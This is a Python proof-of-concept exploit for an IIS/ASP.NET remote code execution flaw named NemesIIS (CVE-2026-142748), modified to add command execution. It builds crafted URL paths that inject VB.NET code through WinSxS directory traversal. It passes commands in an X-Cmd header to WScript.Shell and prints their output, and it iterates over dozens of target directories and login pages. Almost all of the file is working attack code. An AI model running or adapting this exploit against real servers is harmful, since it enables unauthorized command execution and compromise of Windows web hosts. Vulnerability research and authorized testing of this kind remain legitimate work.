```python
#!/usr/bin/env python3
"""
Modified NemesIIS PoC

Original author: Nicolas Krassas (dinosn)
Original repository:
https://github.com/dinosn/CVE-2026-142748

Modifications by: https://github.com/andonovich1/
Changes:
- Added command-execution functionality.

Original copyright:
Copyright (c) 2026 Nicolas Krassas
"""

import argparse
import hashlib
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

LS = "%E2%80%A8"
LQ = "%E2%80%9C"
RQ = "%E2%80%9D"

# --- Mode 1: marker only (original) ---
_MARK_BODY = (
    ":" + RQ + ",1)",
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
    "r.Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "r.Write(" + LQ + "CE:" + RQ + ")",
    "r.Write(System.Environment.MachineName)",
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# --- Mode 2: command via header ---
_CMD_BODY = (
    ":" + RQ + ",1)",
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
    "Dim%20h=HttpContext.Current.Request.Headers(" + LQ + "X-Cmd" + RQ + ")",
    "Dim%20s=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(h)",
    "r.Write(s.StdOut.ReadAll())",
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

_HEADER = "X-NemesIIS"

WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

WINSXS_PAGES = (
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256", "logon.aspx"),
    ("amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e", "Logon.aspx"),
    ("amd64_ram-site-rdp_31bf3856ad364e35_6.3.9600.16384_none_49efcfc9edd491c0", "RDP.aspx"),
    ("amd64_ram-site-fs_31bf3856ad364e35_6.3.9600.16384_none_17416cf2670cc70d", "files.aspx"),
    ("amd64_ram-media-video_31bf3856ad364e35_6.3.9600.16384_none_5e2a1e2128c1b8ba", "Browser.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9", "logon.aspx"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7", "logon.aspx"),
)


def path_universal(winsxs_dir, nonce, body, page="default.aspx"):
    lines = tuple(line.replace("{nonce}", nonce) for line in body)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/" + page + "/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path, cmd=None):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
    )
    if cmd:
        request += "X-Cmd: " + cmd + "\r\n"
    request += "Connection: close\r\n\r\n"
    return parts.hostname, parts.port or (443 if tls else 80), tls, request.encode("ascii")


LEGACY_TLS = set()


def tls_context(insecure, legacy=False):
    context = ssl.create_default_context()
    if insecure:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    if legacy:
        context.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
        try:
            context.set_ciphers("ALL:@SECLEVEL=0")
        except ssl.SSLError:
            context.set_ciphers("ALL")
    return context


def send(host, port, tls, request, timeout, insecure):
    legacy = host in LEGACY_TLS
    while True:
        sock = socket.create_connection((host, port), timeout=timeout)
        try:
            if tls:
                try:
                    sock = tls_context(insecure, legacy).wrap_socket(sock, server_hostname=host)
                except ssl.SSLError as error:
                    if legacy or isinstance(error, ssl.SSLCertVerificationError):
                        raise
                    LEGACY_TLS.add(host)
                    legacy = True
                    print("tls: default handshake failed; retrying with legacy TLS")
                    continue
            sock.settimeout(timeout)
            sock.sendall(request)
            chunks = []
            while True:
                try:
                    chunk = sock.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                chunks.append(chunk)
            return b"".join(chunks)
        finally:
            sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def attempt(host, port, tls, request, timeout, insecure, verbose, cmd=False):
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(head.decode("latin-1"))
        print("body[" + str(len(body)) + "]: " + repr(body[:800]))
    print("status=" + status)

    if cmd:
        # In cmd mode, any 200 with non-empty body that isn't an error page is our output
        parts = status.split(" ")
        if parts[1:2] == ["200"] and len(body) > 0:
            # Filter out common error page markers
            if not re.search(rb"(?i)(Runtime Error|Parser Error|Compilation Error|Bad Request|404)", body):
                print("result=CMD_OUTPUT")
                print(body.decode("latin-1", errors="replace"))
                return True
        if parts[1:2] == ["400"]:
            print("result=REJECTED_400")
        elif parts[1:2] == ["404"]:
            print("result=NOT_FOUND_404")
        elif parts[1:2] == ["500"]:
            print("result=SERVER_ERROR_500")
            if verbose:
                print("hint: page may have compiled but VB.NET failed (C# default? missing COM?)")
        return None
    else:
        # Original marker mode
        found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
        if found:
            print("result=VULNERABLE marker=NEMESIIS-RCE:" + found.group(1).decode("latin-1"))
            return True
        parts = status.split(" ")
        if parts[1:2] == ["400"]:
            print("result=REJECTED_400")
        return parts[1] if len(parts) > 1 and parts[1].isdigit() else None


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC. Authorized testing only.")
    parser.add_argument("--target", required=True,
                        help="base URL, e.g. https://10.129.1.11")
    parser.add_argument("--cmd",
                        help="command to execute (sent via X-Cmd header)")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name (repeatable)")
    parser.add_argument("--page", default="default.aspx",
                        help="page file inside the --winsxs directory")
    parser.add_argument("--nonce",
                        help="8 lowercase hex digits (default: random)")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--insecure", action="store_true")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--verbose", action="store_true")
    args = parser.parse_args()

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")
    nonce = args.nonce or uuid.uuid4().hex[:8]

    body = _CMD_BODY if args.cmd else _MARK_BODY

    if args.winsxs:
        vehicles = [(name, args.page) for name in args.winsxs]
    else:
        vehicles = [(name, "default.aspx") for name in WINSXS_DIRS] + list(WINSXS_PAGES)

    for name, page in vehicles:
        path = path_universal(name, nonce, body, page=page)
        host, port, tls, request = build_request(args.target, path, cmd=args.cmd)
        if args.dry_run:
            print("GET " + path)
            if args.cmd:
                print("X-Cmd: " + args.cmd)
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        print("target=" + args.target + " winsxs=" + name + (" page=" + page if page != "default.aspx" else ""))
        if args.cmd:
            print("cmd=" + args.cmd)
        started = time.monotonic()
        try:
            outcome = attempt(host, port, tls, request, args.timeout, args.insecure, args.verbose, cmd=bool(args.cmd))
        except OSError as error:
            print("error=" + str(error))
            continue
        if outcome is True:
            sys.exit(0)
        if outcome is None:
            print("result=not confirmed")
        else:
            print("result=" + str(outcome))
        if outcome == "400":
            break  # patched or rejected
    sys.exit(1)


if __name__ == "__main__":
    main()
  ```
